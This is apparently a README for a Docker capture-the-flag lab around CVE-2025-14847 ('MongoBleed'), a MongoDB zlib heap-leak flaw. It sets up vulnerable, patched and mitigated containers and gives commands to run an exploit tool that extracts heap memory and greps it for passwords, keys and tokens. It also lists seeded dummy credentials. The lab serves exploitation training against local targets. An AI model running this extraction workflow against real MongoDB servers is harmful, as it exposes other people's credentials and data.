# MongoBleed Lab Environment

Docker-based testing environment for CVE-2025-14847 (MongoBleed) exploitation research.

## Quick Start

```bash
# Start all containers
docker compose up -d

# View logs
docker compose logs -f

# Stop all containers
docker compose down

# Rebuild after changes
docker compose up -d --build
```

## Services

| Service | Port | Version | Status | Description |
|---------|------|---------|--------|-------------|
| vulnerable-44 | 27017 | 4.4.29 | **VULNERABLE** | MongoDB with zlib compression |
| vulnerable-60 | 27018 | 6.0.26 | **VULNERABLE** | MongoDB with zlib compression |
| vulnerable-80 | 27019 | 8.0.16 | **VULNERABLE** | MongoDB with zlib compression |
| patched | 27020 | 8.0.17 | PATCHED | CVE-2025-14847 fixed |
| no-zlib | 27021 | 8.0.16 | MITIGATED | Vulnerable version, zlib disabled |
| dashboard | 8080 | - | - | Monitoring web interface |

## Testing

### Verify Containers Are Running

```bash
# Check container status
docker compose ps

# Test MongoDB connectivity
mongosh --port 27017 --eval "db.runCommand({ping: 1})"
mongosh --port 27018 --eval "db.runCommand({ping: 1})"
mongosh --port 27019 --eval "db.runCommand({ping: 1})"
mongosh --port 27020 --eval "db.runCommand({ping: 1})"
mongosh --port 27021 --eval "db.runCommand({ping: 1})"
```

### View Seeded Data

```bash
# Connect to vulnerable instance and view data
mongosh --port 27017 --eval "use ctf; db.admin_users.find().pretty()"
mongosh --port 27017 --eval "use ctf; db.api_keys.find().pretty()"
mongosh --port 27017 --eval "use ctf; db.config.find().pretty()"
```

### Check Compression Settings

```bash
# Verify zlib is enabled on vulnerable instances
mongosh --port 27017 --eval "db.serverStatus().network"

# Verify zlib is disabled on no-zlib instance
mongosh --port 27021 --eval "db.serverStatus().network"
```

## CTF Challenge

### How It Works

The MongoBleed vulnerability allows attackers to extract uninitialized heap memory from MongoDB servers. **Important:** Heap memory leaks are probabilistic - the exact data leaked depends on what's in memory at the time of exploitation.

To maximize your chances of capturing sensitive data:
1. **Generate database activity** to populate the heap with interesting data
2. **Run multiple extraction rounds** with wide offset ranges
3. **Parse results** for credentials and flags

### Understanding Heap Memory Leaks

Unlike vulnerabilities that read specific files or memory addresses, MongoBleed leaks whatever happens to be in the server's heap at exploitation time. This means:

- You may leak container paths, kernel stats, or MongoDB internals
- Sensitive data (credentials, flags) appears when recently accessed
- Multiple scans increase your chances of finding interesting data
- Each scan may return different results

### Warming Up the Heap

Before exploitation, generate database activity to load sensitive data into memory:

```bash
# Method 1: Query sensitive collections (run inside container)
docker exec mongobleed-vulnerable-44 mongo --eval "
  for(var i=0; i<10; i++) {
    db.getSiblingDB('ctf').admin_users.find().toArray();
    db.getSiblingDB('ctf').api_keys.find().toArray();
    db.getSiblingDB('ctf').flags.find().toArray();
    db.getSiblingDB('ctf').config.find().toArray();
  }
"

# Method 2: Insert and query data with flags
docker exec mongobleed-vulnerable-44 mongo --eval "
  db.getSiblingDB('ctf').temp.insertOne({secret: 'FLAG{m0ng0bl33d_3nv_l34k_2025}'});
  db.getSiblingDB('ctf').temp.find();
"
```

### CTF Flags

Each vulnerable MongoDB instance has seeded data containing flags:

| Port | Version | Flag Location |
|------|---------|---------------|
| 27017 | 4.4.29 | Environment variable `FLAG_1` |
| 27018 | 6.0.26 | Environment variable `FLAG_2` |
| 27019 | 8.0.16 | Environment variable `FLAG_3` |
| All | - | Database: `ctf.flags` collection |

**Flags to find:**
- `FLAG{m0ng0bl33d_3nv_l34k_2025}` - Environment leak
- `FLAG{h34p_m3m0ry_l34k_2025}` - Heap memory leak
- `FLAG{zl1b_d3c0mpr3ss_pwn3d_2025}` - Decompression exploit
- `FLAG{y0u_f0und_th3_h1dd3n_fl4g_2025}` - Hidden flag (harder to find)

### Challenge 1: Detect Vulnerable Instances (Easy)

Scan all instances to identify which are vulnerable:

```bash
cd ../cli
python mongobleed.py -t localhost:27017  # VULNERABLE
python mongobleed.py -t localhost:27018  # VULNERABLE
python mongobleed.py -t localhost:27019  # VULNERABLE
python mongobleed.py -t localhost:27020  # SAFE (patched)
python mongobleed.py -t localhost:27021  # SAFE (no zlib)
```

### Challenge 2: Extract Memory (Medium)

Run the exploit to leak heap memory:

```bash
# Basic extraction (scans offsets 20-8192)
python mongobleed.py -t localhost:27017 -e

# Faster scan with smaller range
python mongobleed.py -t localhost:27017 -e --max-offset 4000

# View leaked data as strings
python mongobleed.py -t localhost:27017 -e --strings
```

### Challenge 3: Find Credentials (Medium)

First warm up the heap, then extract and parse:

```bash
# Step 1: Warm up heap with sensitive data
docker exec mongobleed-vulnerable-44 mongo --eval "
  for(var i=0; i<20; i++) {
    db.getSiblingDB('ctf').admin_users.find().toArray();
    db.getSiblingDB('ctf').api_keys.find().toArray();
  }
"

# Step 2: Extract and parse for credentials
python mongobleed.py -t localhost:27017 -e --credentials

# Step 3: Search output for specific patterns
python mongobleed.py -t localhost:27017 -e --strings | grep -iE 'password|secret|key|token|flag'
```

**Credentials to find:**
- `SuperSecretAdminP@ssw0rd!2025` - Admin password
- `mk_live_aB3xY9zK2mN5pQ8rS1tU4vW7` - API key
- `sk_live_51H3xY9zK2mN5pQ8r...` - Stripe key
- `AKIAIOSFODNN7EXAMPLE` - AWS access key

### Challenge 4: Capture All Flags (Hard)

Run continuous scans while generating database activity:

```bash
# Terminal 1: Generate continuous database activity
watch -n 1 'docker exec mongobleed-vulnerable-44 mongo --eval "db.getSiblingDB(\"ctf\").flags.find()" 2>/dev/null'

# Terminal 2: Run multiple extraction rounds
for i in {1..10}; do
  echo "=== Round $i ==="
  python mongobleed.py -t localhost:27017 -e --strings 2>/dev/null | grep -i flag
done
```

### Verification

Confirm patched/mitigated instances are protected:

```bash
# Patched instance - detection shows SAFE
python mongobleed.py -t localhost:27020 --detect

# No-zlib instance - detection shows SAFE
python mongobleed.py -t localhost:27021 --detect

# Attempting extraction on safe instances yields no sensitive data
python mongobleed.py -t localhost:27020 -e --force  # Will fail or return nothing useful
```

## Seeded Data

The vulnerable containers are pre-populated with realistic sensitive data:

- **admin_users**: Admin accounts with passwords and API keys
- **api_keys**: Stripe, OpenAI, SendGrid, Twilio, AWS credentials
- **connections**: Database connection strings with passwords
- **sessions**: Active user sessions with JWTs
- **customers**: Customer PII (names, emails, addresses)
- **config**: Application secrets (JWT secret, encryption keys)

## Architecture

```
┌─────────────────────────────────────────────────────────────────────────┐
│                         mongobleed-network                               │
│                                                                          │
│  ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐         │
│  │  vulnerable-44  │  │  vulnerable-60  │  │  vulnerable-80  │         │
│  │  MongoDB 4.4.29 │  │  MongoDB 6.0.26 │  │  MongoDB 8.0.16 │         │
│  │  Port: 27017    │  │  Port: 27018    │  │  Port: 27019    │         │
│  │  zlib: ENABLED  │  │  zlib: ENABLED  │  │  zlib: ENABLED  │         │
│  │  [EXPLOITABLE]  │  │  [EXPLOITABLE]  │  │  [EXPLOITABLE]  │         │
│  └─────────────────┘  └─────────────────┘  └─────────────────┘         │
│                                                                          │
│  ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐         │
│  │    patched      │  │    no-zlib      │  │   dashboard     │         │
│  │  MongoDB 8.0.17 │  │  MongoDB 8.0.16 │  │  nginx          │         │
│  │  Port: 27020    │  │  Port: 27021    │  │  Port: 8080     │         │
│  │  zlib: ENABLED  │  │  zlib: DISABLED │  │  Monitoring UI  │         │
│  │  [SECURE]       │  │  [NOT EXPLOIT]  │  │                 │         │
│  └─────────────────┘  └─────────────────┘  └─────────────────┘         │
│                                                                          │
└─────────────────────────────────────────────────────────────────────────┘
```

## Troubleshooting

### Docker Desktop Issues

If you see "500 Internal Server Error" or "request returned Internal Server Error":

```bash
# Check Docker status
docker version

# If server shows errors, restart Docker Desktop:
# macOS: Click Docker icon in menu bar → Restart
# Or from terminal:
killall Docker && open -a Docker

# Wait for Docker to fully start, then restart lab
docker compose down
docker compose up -d
```

### Containers Won't Start

```bash
# Check for port conflicts
lsof -i :27017
lsof -i :27018
lsof -i :27019

# Check Docker logs
docker compose logs vulnerable-44
```

### MongoDB Not Responding

```bash
# Check if mongod is running inside container
docker exec mongobleed-vulnerable-44 ps aux | grep mongod

# Check mongod logs
docker logs mongobleed-vulnerable-44
```

### Data Not Seeded

```bash
# Manually run init script
docker exec mongobleed-vulnerable-44 mongo /docker-entrypoint-initdb.d/init.js

# Verify data exists
docker exec mongobleed-vulnerable-44 mongo --eval "db.getSiblingDB('ctf').admin_users.countDocuments()"
```

### No Sensitive Data in Leaks

Heap memory leaks are probabilistic. If you're not seeing credentials or flags:

```bash
# 1. Warm up the heap first
./warmup-heap.sh 27017 50

# 2. Run multiple extraction rounds
for i in {1..5}; do
  python ../cli/mongobleed.py -t localhost:27017 -e --strings | grep -iE 'flag|password|key'
done

# 3. Try while generating continuous activity
# Terminal 1:
watch -n 0.5 'docker exec mongobleed-vulnerable-44 mongo --eval "db.getSiblingDB(\"ctf\").flags.find()" 2>/dev/null'

# Terminal 2:
python ../cli/mongobleed.py -t localhost:27017 -e --max-offset 10000 --strings
```

## Cleanup

```bash
# Stop and remove containers
docker compose down

# Remove volumes (clears all data)
docker compose down -v

# Remove network
docker network rm mongobleed-network
```
